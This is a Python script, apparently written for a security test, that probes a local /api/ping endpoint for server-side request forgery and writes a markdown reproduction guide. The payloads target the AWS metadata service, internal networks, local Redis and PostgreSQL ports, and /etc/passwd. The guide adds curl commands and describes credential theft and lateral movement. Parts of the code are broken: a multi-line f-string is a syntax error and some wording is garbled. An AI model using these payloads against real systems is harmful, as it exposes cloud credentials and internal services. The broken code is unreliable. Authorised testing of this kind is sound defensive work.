import requests
import json
import base64

def test_ping_endpoint(target, host_param):
    """Test /api/ping endpoint with various payloads"""
    url = f"http://127.0.0.1:4001/api/ping"
    payload = {"host": host_param}
    headers = {"Content-Type": "application/json"}
    
    try:
        resp = requests.post(url, json=payload, headers=headers, timeout=5)
        return resp.status_code, resp.json() if resp.content else None, resp.text
    except Exception as e:
        return None, None, str(e)

def test_ssrf_vectors():
    """Test various SSRF vectors"""
    findings = []
    
    # Test cases with different targets
    test_cases = [
        # Internal IP ranges
        ("169.254.169.254", "AWS Metadata Service"),
        ("10.0.0.1", "Internal Network - Gateway"),
        ("172.16.0.1", "Internal Network"),
        ("192.168.1.1", "Common LAN Gateway"),
        # Local services
        ("127.0.0.1:6379", "Redis Port"),
        ("127.0.0.1:8080", "Web Service Alt"),
        ("127.0.0.1:5432", "PostgreSQL Port"),
        # URLs with protocols
        ("file:///etc/passwd", "File Read Test"),
        ("http://169.254.169.254/latest/meta-data/", "AWS Metadata URL"),
    ]
    
    for host, description in test_cases:
        code, data, err = test_ping_endpoint("127.0.0.1:4001", host)
        if code == 200 and data and data.get('ok') == True:
            findings.append({
                "status": 200,
                "target": host,
                "desc": description,
                "data": data
            })
    
    return findings

def create_repro_file():
    """Create a file with reproduction steps"""
    repro_content = """# SSRF Vulnerability - Reproduction Guide
================================================

## Finding Summary
- Vulnerability: Server-Side Request Forgery (SSRF)
- Target: http://127.0.0.1:4001/api/ping
- Severity: HIGH
- CWE: CWE-918 (Server-Side Request Forgery)

## Technical Details
The /api/ping endpoint accepts a 'host' parameter in JSON body and executes ping
customers against arbitrary hosts/IPs, including internal networks and cloud metadata.

## Reproduction Steps via Terminal:

### Step 1: Test basic SSRF capability
"""
    
    # Add cURL commands for each test case
    test_cases = [
        ("169.254.169.254", "AWS metadata service"),
        ("10.0.0.1", "Internal network gateway"),
        ("127.0.0.1:6379", "Local Redis port"),
        ("http://169.254.169.254/latest/meta-data/", "AWS metadata URL"),
    ]
    
    for host, desc in test_cases:
        repro_content += f"\ncurl -X POST http://127.0.0.1:4001/api/ping \\
     -H 'Content-Type: application/json' \\
     -d '{{"host": "{host}"}}'
# Expected: 200 OK with ping output
"
    
    repro_content += """
## Exploitation Scenarios:

### Scenario 1: Access internal network
- Target: 10.0.0.x range or 172.16.0.x range
- Method: Use /api/ping with internal IP as host parameter
- Risk: Internal service enumeration, potential lateral movement

### Scenario 2: Cloud Metadata Exfiltration
- Target: AWS (169.254.169.254), GCP, Azure metadata endpoints
- Method: Send requests to cloud metadata URLs via the host parameter
- Risk: IAM credentials, instance IDs, security context exposure

### Scenario 3: Local Service Access
- Target: Services on localhost (Redis, databases, admin panels)
- Method: Use IP:port format in host parameter
- Risk: Unauthorized access to local services, potential data exfiltration

## Remediation:
1. Validate and whitelist allowed hosts/IPs
2. Block private/internal IP ranges (RFC 1918, loopback, link-local)
3. Disable outbound connections to metadata endpoints
4. Implement network segmentation between app and internal services
5. Use output encoding to prevent data exfiltration via response body

## References:
- OWASP SSRF: https://owasp.org/www-community/attacks/Server_Side_Request_Forgery_(SSRF)
- CWE-918: https://cwe.mitre.org/data/definitions/918.html
"""
    
    with open("ssrf_findings_repro.md", "w") as f:
        f.write(repro_content)
    
    return "ssrf_findings_repro.md created successfully"

# Main execution
if __name__ == "__main__":
    print("[+] Starting SSRF validation tests...")
    findings = test_ssrf_vectors()
    
    print(f"\n[+] Found {len(findings)} successful SSRF vectors")
    for f in findings:
        print(f"  - {f['desc']}: {f['target']} -> Status {f['status']}")
    
    result = create_repro_file()
    print(f"\n[+] {result}")
    print("\n[+] Summary saved to: ssrf_findings_repro.md")
